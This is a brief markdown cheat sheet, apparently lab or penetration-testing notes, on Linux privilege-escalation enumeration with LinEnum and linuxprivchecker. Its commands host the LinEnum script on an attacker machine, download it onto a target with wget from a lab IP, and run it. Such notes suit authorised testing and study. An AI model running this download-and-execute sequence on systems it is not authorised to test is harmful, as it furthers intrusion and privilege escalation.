## Goal
* To check for vulns and PoE

## LinEnum
* https://github.com/rebootuser/LinEnum
* Script: https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh
* `python -m SimpleHTTPServer 80`
* `wget http://10.10.14.14/LinEnum.sh`
* `chmod 755 LinEnum.sh`
* `./LinEnum.sh -s -k keyword -r report -e /tmp/ -t`
* `less /tmp/report-*`
* **`./LinEnum.sh -s -t`**

## linuxprivchecker
* https://github.com/sleventyeleven/linuxprivchecker
* Run as normal user: linuxprivchecker.py

